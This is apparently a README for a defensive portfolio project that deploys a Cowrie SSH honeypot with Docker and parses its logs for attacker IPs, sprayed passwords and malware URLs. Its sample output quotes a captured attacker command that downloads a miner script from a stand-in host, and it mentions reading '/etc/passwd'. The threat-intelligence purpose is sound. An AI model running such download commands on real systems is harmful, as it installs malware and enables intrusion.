# 🍯 Honeypot Threat Intelligence & Attacker Telemetry Lab

![Honeypot](https://img.shields.io/badge/Security-Honeypot%20Telemetry-orange.svg)
![Threat Intel](https://img.shields.io/badge/Intel-Attacker%20Keystroke%20Logging-blue.svg)
![Docker](https://img.shields.io/badge/Container-Docker%20Compose-brightgreen.svg)

## 📌 Project Overview
This repository contains a **Decoy Honeypot & Threat Intelligence Framework**. It uses Docker to deploy a **Cowrie SSH/Telnet Honeypot** architecture that tricks attackers into fake shell environments, capturing their IP origins, attempted credentials, and executed commands for Threat Intelligence analysis.

---

## 🎯 Key Threat Intelligence Features

* **Decoy SSH Environment:** Emulates a vulnerable Linux shell environment to lure automated botnets and malicious actors.
* **Keystroke & Session Recording:** Records exact commands executed by attackers (`cat /etc/passwd`, downloading malware payloads, `wget`).
* **Threat Intelligence Analytics:** Parses JSON honeypot telemetry to identify top attacking IPs, password dictionaries, and malware URLs.

---

## 📁 Repository Structure

```
honeypot-threat-intelligence-lab/
├── README.md                           # Main portfolio documentation
├── docker-compose.yml                  # Cowrie SSH Decoy Honeypot deployment manifest
├── scripts/
│   └── analyze_honeypot.py             # Threat Intelligence log parser & analytics script
└── logs/
    └── sample_cowrie.json              # Simulated raw Cowrie honeypot telemetry events
```

---

## 🧪 Local Execution & Verification

Run the Honeypot Threat Intelligence Analytics Parser:

```bash
python scripts/analyze_honeypot.py
```

### Expected Output:
```text
==================================================================
   🍯 HONEYPOT THREAT INTELLIGENCE ANALYTICS RUNNER
==================================================================

[+] Parsing Telemetry Log: logs/sample_cowrie.json...
[!] Top Attacking IP Identified: 185.220.101.5 (Attempts: 12)
[!] Most Common Password Spray Attempt: "admin123", "root", "123456"
[!] Captured Malicious Command Payload: "wget http://malware.bad/miner.sh -O /tmp/miner.sh"

==================================================================
[SUCCESS] Threat Intelligence Analysis Complete.
==================================================================
```

---

## 👨‍💻 Author & Contact
* **Portfolio Project by:** Eduardo Mex Rodriguez (EMR) (Defensive Security & Threat Intelligence)
* **LinkedIn:** [Tu Perfil de LinkedIn]
* **GitHub:** [@tu-usuario-github]
